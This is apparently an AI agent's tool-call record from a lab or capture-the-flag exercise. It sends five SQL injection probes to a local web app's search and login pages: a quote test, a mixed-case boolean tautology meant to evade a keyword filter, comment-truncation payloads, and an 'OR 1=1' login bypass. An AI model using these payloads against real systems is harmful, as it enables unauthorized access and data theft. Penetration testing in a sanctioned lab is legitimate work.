# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"search_quote_only","params":{"form":{"username":"admin'"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"单引号回显判定是否转义/SQL错误","tool_name":"do_http_request"},{"identifier":"search_and_tautology","params":{"form":{"username":"admin' aNd '1'='1"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"测试 AND 关键字是否也被过滤及布尔注入有效性","tool_name":"do_http_request"},{"identifier":"login_comment_hash","params":{"form":{"password":"x","username":"admin'#"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"reason":"login.php 使用 # 注释截断密码条件尝试绕过","tool_name":"do_http_request"},{"identifier":"login_comment_dash","params":{"form":{"password":"x","username":"admin'-- -"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"reason":"login.php 使用 -- 注释截断尝试绕过","tool_name":"do_http_request"},{"identifier":"login_or_bypass","params":{"form":{"password":"x","username":"admin' oR 1=1#"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"reason":"login.php OR 恒真 + 注释闭合尝试","tool_name":"do_http_request"}],"identifier":"probe_filter_and_login_sqli"}
```

